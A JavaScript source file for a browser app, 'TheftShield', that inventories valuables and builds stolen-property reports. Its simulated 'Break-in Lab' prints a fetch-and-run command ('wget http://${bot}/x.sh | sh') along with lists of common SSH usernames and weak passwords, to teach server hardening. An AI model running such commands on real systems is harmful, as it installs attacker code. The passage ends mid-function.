/* TheftShield by Forrest Jones. MIT. Everything is stored locally in this browser. */
(() => {
'use strict';
const KEY = 'theftshield.v1';
const $ = (s, r = document) => r.querySelector(s);
const $$ = (s, r = document) => [...r.querySelectorAll(s)];
const esc = s => String(s ?? '').replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const money = n => '$' + Math.round(Number(n) || 0).toLocaleString('en-US');
const cat = id => CATEGORIES.find(c => c.id === id) || CATEGORIES[CATEGORIES.length - 1];
const uid = () => Math.random().toString(36).slice(2, 10);

/* ---------- demo data ---------- */
function demoPhoto(emoji, a, b) {
  const svg = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 160 160"><defs><linearGradient id="g" x1="0" y1="0" x2="1" y2="1"><stop offset="0" stop-color="${a}"/><stop offset="1" stop-color="${b}"/></linearGradient></defs><rect width="160" height="160" fill="url(#g)"/><text x="80" y="104" font-size="76" text-anchor="middle">${emoji}</text></svg>`;
  return 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(svg);
}
function demoState() {
  return {
    v: 1, demo: true, os: 'iphone', riskTab: 'porch',
    items: [
      { id: uid(), name: 'iPhone 15 Pro', cat: 'phone', make: 'Apple', model: 'A3102', serial: 'F2LXK9QWMD', imei: '356789104567891', color: 'Natural titanium', value: 999, bought: '2025-09-22', store: 'Apple Store', marks: 'Crack in lower-left corner of case, blue MagSafe wallet', photo: demoPhoto('📱', '#1e3a8a', '#0ea5e9'), stolen: true },
      { id: uid(), name: 'Trek FX 3 Disc', cat: 'bike', make: 'Trek', model: 'FX 3 Disc', serial: 'WTU312C0458K', color: 'Matte blue', value: 1049, bought: '2024-04-13', store: 'Trek Bicycle Store', marks: 'Sticker on top tube, rear rack, scratched left crank', photo: demoPhoto('🚲', '#065f46', '#34d399'), stolen: false },
      { id: uid(), name: 'Honda Civic', cat: 'car', make: 'Honda', model: 'Civic LX', vin: '1HGBH41JXMN109186', plate: 'TX ABC-1234', color: 'Silver', value: 18500, bought: '2022-07-01', store: 'Private sale', marks: 'Dent on rear bumper, parking permit in windshield', photo: demoPhoto('🚗', '#7c2d12', '#fb923c'), stolen: false },
      { id: uid(), name: 'MacBook Air 13"', cat: 'laptop', make: 'Apple', model: 'M3 2024', serial: 'C02ZK1ABMD6T', color: 'Midnight', value: 1099, bought: '2024-08-30', store: 'Best Buy', marks: 'Hacker stickers on lid', photo: demoPhoto('💻', '#312e81', '#818cf8'), stolen: false },
      { id: uid(), name: 'DeWalt 20V drill kit', cat: 'tool', make: 'DeWalt', model: 'DCD771C2', serial: '', color: 'Yellow', value: 159, bought: '2023-11-24', store: 'Home Depot', marks: 'Initials “FJ” engraved on battery', photo: '', stolen: false }
    ],
    lock: { 'i-pass': true, 'i-find': true, 'i-2fa': true, 'c-mfa': true },
    risk: { porch: { 0: false, 1: true, 2: false, 3: true, 4: true, 5: false, 6: false }, car: { 0: true, 1: false, 2: true, 3: false, 4: false } , bike: { 0: true, 1: true, 2: false, 3: true } },
    sos: { picked: ['phone'], start: null, done: {}, notes: '' },
    report: { name: 'Forrest Jones', contact: '', when: '', where: '', caseNo: '', scope: 'stolen' },
    lab: { pw: true, root: true, weak: true, fw: false, f2b: false }
  };
}
function blankState() {
  return { v: 1, demo: false, os: 'iphone', riskTab: 'porch', items: [], lock: {}, risk: {}, sos: { picked: ['phone'], start: null, done: {}, notes: '' }, report: { name: '', contact: '', when: '', where: '', caseNo: '', scope: 'stolen' }, lab: { pw: true, root: true, weak: true, fw: false, f2b: false } };
}
let S;
try { S = JSON.parse(localStorage.getItem(KEY)) || demoState(); } catch { S = demoState(); }
S = Object.assign(blankState(), S);
function save() {
  try { localStorage.setItem(KEY, JSON.stringify(S)); }
  catch { toast('Storage is full. Try a smaller photo or download a backup.'); }
}

function toast(msg) {
  const t = $('#toast'); t.textContent = msg; t.classList.add('on');
  clearTimeout(toast.t); toast.t = setTimeout(() => t.classList.remove('on'), 2600);
}

/* ---------- scores ---------- */
function areaScore(card) {
  const ans = S.risk[card.id] || {};
  const answered = Object.keys(ans).length;
  const total = card.q.reduce((a, q) => a + q[1], 0);
  const yes = card.q.reduce((a, q, i) => a + (ans[i] === true ? q[1] : 0), 0);
  return { pct: Math.round(100 * yes / total), answered, n: card.q.length };
}
function level(s) {
  if (!s.answered) return ['Not checked', 'lv-unk', '#5b6b8c'];
  if (s.pct >= 80) return ['Low risk', 'lv-low', 'var(--acc)'];
  if (s.pct >= 50) return ['Medium risk', 'lv-med', 'var(--warn)'];
  return ['High risk', 'lv-high', 'var(--bad)'];
}
function lockSteps() { return [...LOCKDOWN[S.os], ...LOCKDOWN.accounts]; }
function lockPct() { const st = lockSteps(); return Math.round(100 * st.filter(s => S.lock[s.id]).length / st.length); }
function hasId(it) { return !!(it.serial || it.imei || it.vin); }
function vaultPct() { return S.items.length ? Math.round(100 * S.items.filter(i => hasId(i) && i.photo).length / S.items.length) : 0; }
function riskPct() { return Math.round(SCORECARDS.reduce((a, c) => a + areaScore(c).pct, 0) / SCORECARDS.length); }
function shield() { return Math.round(.4 * riskPct() + .3 * lockPct() + .3 * vaultPct()); }

/* ---------- router ---------- */
const VIEWS = ['home', 'vault', 'lock', 'sos', 'risk', 'report'];
function go(v, push = true) {
  if (!VIEWS.includes(v)) v = 'home';
  VIEWS.forEach(x => { $('#view-' + x).hidden = x !== v; });
  $$('.tabs button').forEach(b => { if (b.dataset.go === v) b.setAttribute('aria-current', 'page'); else b.removeAttribute('aria-current'); });
  if (push && location.hash !== '#' + v) history.replaceState(null, '', '#' + v);
  render(v);
  window.scrollTo(0, 0);
  $('#main').focus({ preventScroll: true });
}
document.addEventListener('click', e => {
  const g = e.target.closest('[data-go]'); if (g) { e.preventDefault(); go(g.dataset.go); }
  const r = e.target.closest('[data-report]'); if (r) { e.preventDefault(); go('report'); }
});
window.addEventListener('hashchange', () => go(location.hash.slice(1), false));

function render(v) {
  $('#demoBanner').hidden = !S.demo;
  ({ home: renderHome, vault: renderVault, lock: renderLock, sos: renderSos, risk: renderRisk, report: renderReport })[v]?.();
}

/* ---------- home ---------- */
function renderHome() {
  const sc = shield();
  const ring = $('#shieldRing');
  ring.style.strokeDashoffset = 326.7 * (1 - sc / 100);
  ring.style.stroke = sc >= 75 ? 'var(--acc)' : sc >= 45 ? 'var(--warn)' : 'var(--bad)';
  $('#shieldScore').textContent = sc;
  $('#shieldTitle').textContent = sc >= 75 ? 'You’re a hard target' : sc >= 45 ? 'Good start. Close the gaps' : 'Let’s lock things down';
  const stolen = S.items.filter(i => i.stolen).length;
  $('#shieldSub').textContent = stolen ? `${stolen} item${stolen > 1 ? 's' : ''} marked stolen. Your report is ready to print.` : 'Thieves pick easy targets. Every step below makes you a harder one.';
  $('#stItems').textContent = S.items.length;
  $('#stValue').textContent = money(S.items.reduce((a, i) => a + (+i.value || 0), 0));
  $('#stLock').textContent = lockPct() + '%';
  // next moves
  const moves = [];
  if (stolen) moves.push(['🧾', 'Print your police & insurance report', `${stolen} stolen item${stolen > 1 ? 's' : ''} with serials and photos`, 'report']);
  const nextLock = lockSteps().find(s => !S.lock[s.id]);
  if (nextLock) moves.push(['🔒', nextLock.t, 'Phone lockdown · ' + nextLock.src, 'lock']);
  if (!S.items.length) moves.push(['🗄️', 'Log your first valuable', 'Photo + serial takes 30 seconds', 'vault']);
  const noId = S.items.find(i => !hasId(i));
  if (noId) moves.push(['🔢', `Add a serial number for “${noId.name}”`, 'Police can’t return what they can’t identify', 'vault']);
  const fixes = [];
  SCORECARDS.forEach(c => c.q.forEach((q, i) => { if ((S.risk[c.id] || {})[i] === false) fixes.push([q[1], c, q]); }));
  fixes.sort((a, b) => b[0] - a[0]).slice(0, 2).forEach(([, c, q]) => moves.push([c.icon, q[2], c.title + ' · quick win', 'risk', c.id]));
  const unchecked = SCORECARDS.find(c => !areaScore(c).answered);
  if (unchecked) moves.push([unchecked.icon, `Take the ${unchecked.title} risk check`, '1 minute', 'risk', unchecked.id]);
  $('#nextMoves').innerHTML = moves.slice(0, 4).map(m => `<li><span class="ico" aria-hidden="true">${m[0]}</span><span class="mt">${esc(m[1])}<small>${esc(m[2])}</small></span><button class="btn small" data-go="${m[3]}" ${m[4] ? `data-area="${m[4]}"` : ''}>Go</button></li>`).join('') || '<li>Everything’s done. Nice work.</li>';
  $$('#nextMoves [data-area]').forEach(b => b.addEventListener('click', () => { S.riskTab = b.dataset.area; save(); renderRisk(); }));
  $('#homeRisk').innerHTML = SCORECARDS.map(c => { const s = areaScore(c), [l, cls, col] = level(s); return `<button class="risk-tile" data-area="${c.id}"><div>${c.icon} <strong>${esc(c.title)}</strong></div><div class="lvl ${cls}">${l}${s.answered ? ' · ' + s.pct + '%' : ''}</div><div class="bar"><i style="width:${s.answered ? s.pct : 0}%;background:${col}"></i></div></button>`; }).join('');
  $$('#homeRisk .risk-tile').forEach(b => b.addEventListener('click', () => { S.riskTab = b.dataset.area; save(); go('risk'); }));
}

/* ---------- vault ---------- */
function registryLinks(it) {
  const out = [];
  if (it.cat === 'bike' && it.serial) out.push(`<a class="btn small" target="_blank" rel="noopener" href="https://bikeindex.org/bikes?serial=${encodeURIComponent(it.serial)}&stolenness=all">Bike Index lookup ↗</a>`);
  if (it.cat === 'bike' && !it.serial) out.push(`<a class="btn small" target="_blank" rel="noopener" href="${LINKS.bikeIndex}">Register on Bike Index ↗</a>`);
  if (it.cat === 'car') out.push(`<a class="btn small" target="_blank" rel="noopener" href="${LINKS.vinCheck}">NICB VINCheck ↗</a>`);
  if (it.cat === 'phone') out.push(`<a class="btn small" target="_blank" rel="noopener" href="${it.make === 'Apple' ? LINKS.icloudFind : LINKS.findHub}">${it.make === 'Apple' ? 'iCloud Find My' : 'Find Hub'} ↗</a>`);
  return out.join('');
}
function renderVault() {
  const q = ($('#vaultSearch').value || '').toLowerCase().trim();
  const items = S.items.filter(i => !q || [i.name, i.make, i.model, i.serial, i.imei, i.vin, i.plate, i.color].join(' ').toLowerCase().includes(q));
  const total = S.items.reduce((a, i) => a + (+i.value || 0), 0);
  const stolen = S.items.filter(i => i.stolen);
  $('#vaultTotals').innerHTML = `<span><b>${S.items.length}</b> items</span><span>·</span><span><b>${money(total)}</b> total value</span><span>·</span><span><b>${S.items.filter(hasId).length}</b> with serial/IMEI/VIN</span>${stolen.length ? `<span>·</span><span style="color:#fda4af"><b>${stolen.length}</b> stolen</span>` : ''}`;
  $('#vaultList').innerHTML = items.length ? items.map(it => {
    const c = cat(it.cat);
    const ids = [it.serial && 'S/N ' + it.serial, it.imei && 'IMEI ' + it.imei, it.vin && 'VIN ' + it.vin, it.plate && 'Plate ' + it.plate].filter(Boolean);
    return `<li class="item ${it.stolen ? 'stolen' : ''}">
      <div class="thumb">${it.photo ? `<img src="${esc(it.photo)}" alt="Photo of ${esc(it.name)}">` : `<span aria-hidden="true">${c.icon}</span>`}</div>
      <div class="meta"><h3>${esc(it.name)}${it.stolen ? '<span class="flag s">STOLEN</span>' : ''}${!hasId(it) ? '<span class="flag w">No serial</span>' : ''}</h3>
        <div class="muted" style="font-size:13px">${esc(c.label)}${it.value ? ' · ' + money(it.value) : ''}${it.color ? ' · ' + esc(it.color) : ''}</div>
        <div class="ids">${ids.map(esc).join('<br>') || '<span class="muted">Add a serial number so police can identify it</span>'}</div>
        <div class="acts"><button class="btn small" data-edit="${it.id}">Edit</button><button class="btn small" data-stolen="${it.id}">${it.stolen ? 'Recovered' : 'Mark stolen'}</button>${registryLinks(it)}</div>
      </div></li>`;
  }).join('') : `<li class="empty">${q ? 'No matches.' : 'Your vault is empty. Tap <b>+ Add item</b> and start with your phone.'}</li>`;
}
$('#vaultSearch').addEventListener('input', renderVault);
$('#vaultList').addEventListener('click', e => {
  const ed = e.target.closest('[data-edit]'); if (ed) openItem(ed.dataset.edit);
  const st = e.target.closest('[data-stolen]');
  if (st) { const it = S.items.find(i => i.id === st.dataset.stolen); it.stolen = !it.stolen; save(); renderVault(); toast(it.stolen ? `${it.name} marked stolen. It's on your report.` : `Glad you got ${it.name} back.`); }
});

/* item dialog */
const dlg = $('#itemDlg'), form = $('#itemForm');
let editing = null, pendingPhoto = '';
form.elements.cat.innerHTML = CATEGORIES.map(c => `<option value="${c.id}">${c.icon} ${esc(c.label)}</option>`).join('');
function syncCat() { form.className = 'show-' + form.elements.cat.value; }
form.elements.cat.addEventListener('change', syncCat);
function setPrev(src, c) { $('#photoPrev').innerHTML = src ? `<img src="${esc(src)}" alt="">` : (cat(c).icon || '📷'); }
function openItem(id) {
  editing = id ? S.items.find(i => i.id === id) : null;
  form.reset();
  const it = editing || { cat: 'phone' };
  ['name', 'cat', 'make', 'model', 'serial', 'imei', 'vin', 'plate', 'color', 'value', 'bought', 'store', 'marks'].forEach(k => { form.elements[k].value = it[k] ?? ''; });
  form.elements.cat.value = it.cat || 'phone';
  form.elements.stolen.checked = !!it.stolen;
  pendingPhoto = it.photo || '';
  setPrev(pendingPhoto, it.cat);
  $('#dlgTitle').textContent = editing ? 'Edit item' : 'Add item';
  $('#delItem').hidden = !editing;
  syncCat();
  dlg.showModal();
  form.elements.name.focus();
}
$('#addItem').addEventListener('click', () => openItem());
$('#cancelItem').addEventListener('click', () => dlg.close());
$('#delItem').addEventListener('click', () => {
  if (editing && confirm(`Delete ${editing.name}?`)) { S.items = S.items.filter(i => i !== editing); save(); dlg.close(); renderVault(); toast('Deleted'); }
});
$('#itemPhoto').addEventListener('change', e => {
  const f = e.target.files[0]; if (!f) return;
  const rd = new FileReader();
  rd.onload = () => { const img = new Image(); img.onload = () => {
    const m = 640, s = Math.min(1, m / Math.max(img.width, img.height));
    const cv = document.createElement('canvas'); cv.width = Math.round(img.width * s); cv.height = Math.round(img.height * s);
    cv.getContext('2d').drawImage(img, 0, 0, cv.width, cv.height);
    pendingPhoto = cv.toDataURL('image/jpeg', .72); setPrev(pendingPhoto);
  }; img.src = rd.result; };
  rd.readAsDataURL(f);
});
form.addEventListener('submit', e => {
  e.preventDefault();
  const d = Object.fromEntries(new FormData(form));
  const rec = { name: d.name.trim(), cat: d.cat, make: d.make.trim(), model: d.model.trim(), serial: d.serial.trim().toUpperCase(), imei: d.imei.replace(/\D/g, ''), vin: d.vin.trim().toUpperCase(), plate: d.plate.trim().toUpperCase(), color: d.color.trim(), value: d.value ? +d.value : '', bought: d.bought, store: d.store.trim(), marks: d.marks.trim(), stolen: form.elements.stolen.checked, photo: pendingPhoto };
  if (!rec.name) return;
  if (rec.imei && rec.imei.length !== 15) toast('Heads up: an IMEI is usually 15 digits.');
  if (rec.vin && rec.vin.length !== 17) toast('Heads up: a VIN is 17 characters.');
  if (editing) Object.assign(editing, rec); else S.items.unshift({ id: uid(), ...rec });
  save(); dlg.close(); renderVault(); if (!rec.imei || rec.imei.length === 15) toast(editing ? 'Saved' : 'Added to your vault');
});

/* backup */
$('#exportJson').addEventListener('click', () => {
  const blob = new Blob([JSON.stringify({ app: 'TheftShield', exported: new Date().toISOString(), items: S.items }, null, 2)], { type: 'application/json' });
  const a = Object.assign(document.createElement('a'), { href: URL.createObjectURL(blob), download: 'theftshield-backup.json' });
  document.body.append(a); a.click(); a.remove(); setTimeout(() => URL.revokeObjectURL(a.href), 1000);
  toast('Backup downloaded');
});
$('#importJson').addEventListener('change', e => {
  const f = e.target.files[0]; if (!f) return;
  f.text().then(t => { const d = JSON.parse(t); if (!Array.isArray(d.items)) throw 0; S.items = d.items.map(i => ({ ...i, id: i.id || uid() })); save(); renderVault(); toast(`Restored ${S.items.length} items`); }).catch(() => toast('That file isn’t a TheftShield backup.'));
  e.target.value = '';
});

/* ---------- lockdown ---------- */
function stepHtml(s, store) {
  const done = !!store[s.id];
  const link = s.internal ? `<a href="#${s.internal}" data-go="${s.internal}">Open Vault</a>` : `<a href="${s.link}" target="_blank" rel="noopener">${esc(s.src)} ↗</a>`;
  return `<li class="step ${done ? 'done' : ''}"><input type="checkbox" id="ck-${s.id}" data-step="${s.id}" ${done ? 'checked' : ''}><div class="body"><label class="st" for="ck-${s.id}">${esc(s.t)}</label><p>${esc(s.how)}</p><div class="links">${link}</div></div></li>`;
}
function renderLock() {
  $$('.seg button').forEach(b => b.setAttribute('aria-selected', b.dataset.os === S.os));
  $('#lockList').innerHTML = LOCKDOWN[S.os].map(s => stepHtml(s, S.lock)).join('');
  $('#acctList').innerHTML = LOCKDOWN.accounts.map(s => stepHtml(s, S.lock)).join('');
  $('#lockPct').textContent = lockPct() + '% done';
}
$$('.seg button').forEach(b => b.addEventListener('click', () => { S.os = b.dataset.os; save(); renderLock(); }));
$('#view-lock').addEventListener('change', e => {
  const id = e.target.dataset.step; if (!id) return;
  S.lock[id] = e.target.checked; if (!e.target.checked) delete S.lock[id];
  save(); renderLock();
  if (lockPct() === 100) toast('🔒 Phone fully locked down. Thieves get a brick.');
  $('#ck-' + id)?.focus();
});

/* ---------- SOS ---------- */
function fmt(sec) { sec = Math.max(0, Math.floor(sec)); const h = Math.floor(sec / 3600), m = Math.floor(sec % 3600 / 60), s = sec % 60; return (h ? h + ':' + String(m).padStart(2, '0') : String(m).padStart(2, '0')) + ':' + String(s).padStart(2, '0'); }
function dueLabel(min) { return min === 0 ? 'Now' : min < 60 ? `${min} min` : min < 1440 ? `${min / 60} hr` : min < 10080 ? `${min / 1440} day${min > 1440 ? 's' : ''}` : 'Later'; }
function sosSteps() {
  const seen = new Set(), out = [...SOS.always];
  S.sos.picked.forEach(p => (SOS[p] || []).forEach(s => { if (!seen.has(s.id)) { seen.add(s.id); out.push(s); } }));
  return out.sort((a, b) => a.min - b.min);
}
function renderSos() {
  $('#sosPick').innerHTML = SOS_SCENARIOS.map(s => `<button class="chip" aria-pressed="${S.sos.picked.includes(s.id)}" data-sc="${s.id}"><span aria-hidden="true">${s.icon}</span> ${esc(s.label)}</button>`).join('');
  $('#sosNotes').value = S.sos.notes || '';
  $('#sosStart').textContent = S.sos.start ? 'Clock running' : 'Start the clock';
  $('#sosStart').disabled = !!S.sos.start;
  drawSosList();
}
function drawSosList() {
  const el = S.sos.start ? (Date.now() - S.sos.start) / 1000 : null;
  $('#sosClock').textContent = el == null ? '--:--' : fmt(el);
  $('#sosList').innerHTML = sosSteps().map(s => {
    const done = S.sos.done[s.id];
    let cls = '', lbl = 'Within ' + dueLabel(s.min);
    if (s.min === 0) lbl = 'Now';
    if (done) { cls = 'ok'; lbl = S.sos.start ? '✓ +' + fmt((done - S.sos.start) / 1000) : '✓ Done'; }
    else if (el != null && el > s.min * 60) { cls = 'now'; lbl = 'Do this now'; }
    const links = (s.links || []).map(([t, u]) => `<a href="${u}" target="_blank" rel="noopener">${esc(t)} ↗</a>`).join('') + (s.report ? `<a href="#report" data-report>🧾 Build police report</a>` : '');
    return `<li class="step ${done ? 'done' : ''}"><input type="checkbox" id="sk-${s.id}" data-sos="${s.id}" ${done ? 'checked' : ''}><div class="body"><label class="st" for="sk-${s.id}">${esc(s.t)}</label>${s.how ? `<p>${esc(s.how)}</p>` : ''}${links ? `<div class="links">${links}</div>` : ''}</div><span class="due ${cls}">${lbl}</span></li>`;
  }).join('');
}
$('#sosPick').addEventListener('click', e => {
  const b = e.target.closest('[data-sc]'); if (!b) return;
  const id = b.dataset.sc, p = S.sos.picked;
  S.sos.picked = p.includes(id) ? p.filter(x => x !== id) : [...p, id];
  save(); renderSos();
  $(`[data-sc="${id}"]`).focus();
});
$('#sosList').addEventListener('change', e => {
  const id = e.target.dataset.sos; if (!id) return;
  if (e.target.checked) S.sos.done[id] = Date.now(); else delete S.sos.done[id];
  save(); drawSosList(); $('#sk-' + id)?.focus();
});
$('#sosStart').addEventListener('click', () => { S.sos.start = Date.now(); save(); renderSos(); toast('Clock started. Work top to bottom.'); });
$('#sosReset').addEventListener('click', () => { S.sos.start = null; S.sos.done = {}; save(); renderSos(); });
$('#sosNotes').addEventListener('input', e => { S.sos.notes = e.target.value; save(); });
setInterval(() => { if (!$('#view-sos').hidden && S.sos.start) { $('#sosClock').textContent = fmt((Date.now() - S.sos.start) / 1000); } }, 1000);
setInterval(() => { if (!$('#view-sos').hidden && S.sos.start && !document.activeElement?.dataset?.sos) drawSosList(); }, 30000);

/* ---------- risk ---------- */
function renderRisk() {
  const card = SCORECARDS.find(c => c.id === S.riskTab) || SCORECARDS[0];
  $('#riskTabs').innerHTML = SCORECARDS.map(c => `<button class="chip" role="tab" aria-selected="${c.id === card.id}" data-rt="${c.id}"><span aria-hidden="true">${c.icon}</span> ${esc(c.title)}</button>`).join('');
  const ans = S.risk[card.id] || {}, s = areaScore(card), [l, cls] = level(s);
  const wins = card.q.map((q, i) => ans[i] === false ? q[2] : null).filter(Boolean);
  $('#riskCard').innerHTML = `<div class="score-head"><h2 style="margin:0">${card.icon} ${esc(card.title)}</h2><div><div class="big-score ${cls}">${s.answered ? s.pct + '%' : '–'}</div><div class="${cls}" style="font-weight:700;font-size:13px">${l} · ${s.answered}/${s.n} answered</div></div></div>
    ${card.q.map((q, i) => `<div class="q"><span id="q-${card.id}-${i}">${esc(q[0])}</span><div class="yn" role="group" aria-labelledby="q-${card.id}-${i}"><button class="y" data-q="${i}" data-a="1" aria-pressed="${ans[i] === true}">Yes</button><button class="n" data-q="${i}" data-a="0" aria-pressed="${ans[i] === false}">No</button></div></div>`).join('')}
    ${wins.length ? `<h3 style="margin-top:14px">⚡ Quick wins</h3><ol class="wins">${wins.map(w => `<li>${esc(w)}</li>`).join('')}</ol>` : ''}
    ${card.id === 'server' ? `<div class="links" style="display:flex;gap:8px;flex-wrap:wrap;margin-top:12px;font-size:13px"><a href="${LINKS.ubuntuSSH}" target="_blank" rel="noopener">Ubuntu: OpenSSH ↗</a><a href="${LINKS.ubuntuFw}" target="_blank" rel="noopener">Ubuntu: firewall ↗</a><a href="${LINKS.ubuntuUpd}" target="_blank" rel="noopener">Ubuntu: auto updates ↗</a><a href="${LINKS.fail2ban}" target="_blank" rel="noopener">fail2ban ↗</a><a href="${LINKS.cisaMfa}" target="_blank" rel="noopener">CISA: MFA ↗</a></div>` : ''}
    ${card.id === 'porch' ? `<p class="muted" style="font-size:13px;margin-top:12px">Mail stolen? <a href="${LINKS.uspis}" target="_blank" rel="noopener">Report to USPIS ↗</a> · See mail before it arrives: <a href="${LINKS.informed}" target="_blank" rel="noopener">Informed Delivery ↗</a></p>` : ''}
    ${card.id === 'bike' ? `<p class="muted" style="font-size:13px;margin-top:12px"><a href="${LINKS.bikeIndex}" target="_blank" rel="noopener">Register your bike free on Bike Index ↗</a></p>` : ''}`;
  $('#lab').hidden = card.id !== 'server';
  if (card.id === 'server') renderLabToggles();
}
$('#riskTabs').addEventListener('click', e => { const b = e.target.closest('[data-rt]'); if (!b) return; S.riskTab = b.dataset.rt; save(); renderRisk(); $(`[data-rt="${b.dataset.rt}"]`).focus(); });
$('#riskCard').addEventListener('click', e => {
  const b = e.target.closest('[data-q]'); if (!b) return;
  const a = S.risk[S.riskTab] = S.risk[S.riskTab] || {};
  const v = b.dataset.a === '1';
  if (a[b.dataset.q] === v) delete a[b.dataset.q]; else a[b.dataset.q] = v;
  save(); renderRisk(); $(`#riskCard [data-q="${b.dataset.q}"][data-a="${b.dataset.a}"]`).focus();
});

/* ---------- Break-in Lab (simulation) ---------- */
const LAB_T = [['pw', 'Password login allowed', false], ['root', 'Root can log in over SSH', false], ['weak', 'Weak password (admin123)', false], ['fw', 'Firewall: SSH only from my IP', true], ['f2b', 'fail2ban: ban after 3 misses', true]];
function renderLabToggles() {
  $('#labToggles').innerHTML = LAB_T.map(([k, t, good]) => `<label class="tg"><input type="checkbox" data-lab="${k}" ${S.lab[k] ? 'checked' : ''}> <span>${good ? '🛡️' : '⚠️'} ${esc(t)}</span></label>`).join('');
}
$('#labToggles').addEventListener('change', e => { const k = e.target.dataset.lab; if (!k) return; S.lab[k] = e.target.checked; save(); });
let labTimer = null;
$('#labRun').addEventListener('click', () => {
  if (labTimer) { clearInterval(labTimer); labTimer = null; }
  const L = S.lab, log = $('#labLog');
  const nets = ['192.0.2.', '198.51.100.', '203.0.113.'];
  const users = ['root', 'admin', 'ubuntu', 'test', 'oracle', 'pi', 'user', 'postgres', 'git', 'admin'];
  const pwds = ['123456', 'password', 'root', 'admin', 'qwerty', '1q2w3e', 'ubuntu', 'raspberry', 'admin123'];
  let i = 0, tries = 0, blocked = 0, sec = 0; const fails = {}, banned = new Set();
  let breached = false;
  log.innerHTML = ''; $('#labStatus').textContent = 'Server online…'; $('#labStatus').style.color = 'var(--warn)';
  const line = (h) => { log.insertAdjacentHTML('beforeend', h + '\n'); log.scrollTop = log.scrollHeight; };
  const ts = () => { const d = new Date(Date.UTC(2026, 10, 30, 14, 0, 0) + sec * 1000); return d.toISOString().slice(11, 19); };
  line(`<span class="y">${ts()} server: online at 192.0.2.74 · ports open: ${L.fw ? '22 (allowlist: your IP only)' : '22 (ssh) to the whole internet'}</span>`);
  const total = 46;
  labTimer = setInterval(() => {
    sec += 3 + Math.floor(Math.random() * 25);
    const bot = i % 2 === 0 ? '198.51.100.23' : nets[i % 3] + (17 + (i * 37) % 200); // one persistent brute-forcer + drive-by scanners
    const u = users[i % users.length], p = pwds[i % pwds.length];
    const port = 40000 + (i * 7919) % 25000;
    tries++;
    const winning = i === 30; // the attempt that would guess the weak password
    const user = winning ? (L.root ? 'root' : 'admin') : u;
    if (L.fw) { blocked++; line(`${ts()} kernel: [UFW BLOCK] SRC=${bot} DST=192.0.2.74 PROTO=TCP DPT=22`); }
    else if (banned.has(bot)) { blocked++; line(`<span class="g">${ts()} fail2ban: ${bot} is banned, connection dropped</span>`); }
    else if (!L.pw) { blocked++; line(`${ts()} sshd: Connection closed by authenticating user ${user} ${bot} port ${port} [preauth] (keys only)`); }
    else if (user === 'root' && !L.root) { blocked++; line(`${ts()} sshd: Failed password for root from ${bot} port ${port} ssh2 (root login disabled)`); fails[bot] = (fails[bot] || 0) + 1; }
    else if (winning && L.weak) {
      breached = true;
      line(`<span class="b">${ts()} sshd: Accepted password for ${user} from ${bot} port ${port} ssh2</span>`);
      line(`<span class="b">${ts()} ${user}@server: wget http://${bot}/x.sh | sh   ← bot installs a crypto-miner</span>`);
    } else { blocked++; line(`${ts()} sshd: Failed password for ${user} from ${bot} port ${port} ssh2 (tried “${p}”)`); fails[bot] = (fails[bot] || 0) + 1; }
    if (L.f2b && !L.fw && fails[bot] >= 3 && !banned.has(bot)) { banned.add(bot); line(`<span class="g">${ts()} fail2ban: Ban ${bot} (3 failed logins)</span>`); }
    $('#labTries').textContent = tries; $('#labBlocked').textContent = blocked; $('#labBanned').textContent = banned.size;
    i++;
    if (breached || i >= total) {
      clearInterval(labTimer); labTimer = null;
      const st = $('#labStatus');
      if (breached) { st.textContent = `💀 Broken into after ${Math.round(sec / 60)} minutes. Fix the ⚠️ settings and try again.`; st.style.color = 'var(--bad)'; }
      else { st.textContent = `🛡️ Held for ${Math.round(sec / 60)} min: ${blocked} of ${tries} attempts blocked.`; st.style.color = 'var(--acc)'; }
    }
  }, 110);
});

/* ---------- report ---------- */
$('#openReport').addEventListener('click', () => go('report'));
const RF = { rName: 'name', rContact: 'contact', rWhen: 'when', rWhere: 'where', rCase: 'caseNo', rScope: 'scope' };
function reportItems() { return S.report.scope === 'all' ? S.items : S.items.filter(i => i.stolen); }
function renderReport() {
  Object.entries(RF).forEach(([id, k]) => { $('#' + id).value = S.report[k] || (k === 'scope' ? 'stolen' : ''); });
  drawReport();
}
function drawReport() {
  const r = S.report, items = reportItems();
  const total = items.reduce((a, i) => a + (+i.value || 0), 0);
  const row = (k, v) => v ? `<tr><th>${k}</th><td>${v}</td></tr>` : '';
  const when = r.when ? new Date(r.when).toLocaleString('en-US', { dateStyle: 'medium', timeStyle: 'short' }) : '';
  $('#reportDoc').innerHTML = `<h2>Stolen Property Report</h2><p class="sub">Prepared ${new Date().toLocaleDateString('en-US', { dateStyle: 'long' })} with TheftShield · For police and insurance use</p>
    <table>${row('Owner', esc(r.name) || '________________')}${row('Contact', esc(r.contact) || '________________')}${row('Date / time of theft', esc(when) || '________________')}${row('Location', esc(r.where) || '________________')}${row('Police report #', esc(r.caseNo) || '________________')}${row('Items listed', items.length + (r.scope === 'all' ? ' (full inventory)' : ' (stolen)'))}${row('Total estimated value', money(total))}${S.sos.notes ? row('Incident notes', esc(S.sos.notes)) : ''}</table>
    ${items.length ? items.map((it, n) => `<div class="ritem">${it.photo ? `<img src="${esc(it.photo)}" alt="Photo of ${esc(it.name)}">` : `<div class="ph" aria-hidden="true">${cat(it.cat).icon}</div>`}<table>
      ${row('#' + (n + 1) + ' Item', '<b>' + esc(it.name) + '</b>' + (it.stolen ? ' (STOLEN)' : ''))}${row('Category', esc(cat(it.cat).label))}${row('Make / model', esc([it.make, it.model].filter(Boolean).join(' ')))}
      ${row('Serial number', it.serial && `<span class="mono">${esc(it.serial)}</span>`)}${row('IMEI', it.imei && `<span class="mono">${esc(it.imei)}</span>`)}${row('VIN', it.vin && `<span class="mono">${esc(it.vin)}</span>`)}${row('License plate', esc(it.plate))}
      ${row('Color', esc(it.color))}${row('Identifying marks', esc(it.marks))}${row('Purchased', esc([it.bought, it.store].filter(Boolean).join(' · ')))}${row('Value', it.value ? money(it.value) : '')}</table></div>`).join('')
      : '<p><em>No items selected. Mark items as stolen in your Vault, or switch “Include” to every item.</em></p>'}
    <div class="sig"><div>Owner signature</div><div>Date</div></div>`;
}
Object.entries(RF).forEach(([id, k]) => $('#' + id).addEventListener('input', e => { S.report[k] = e.target.value; save(); drawReport(); }));
$('#printReport').addEventListener('click', () => window.print());
$('#copyReport').addEventListener('click', () => {
  const r = S.report, items = reportItems();
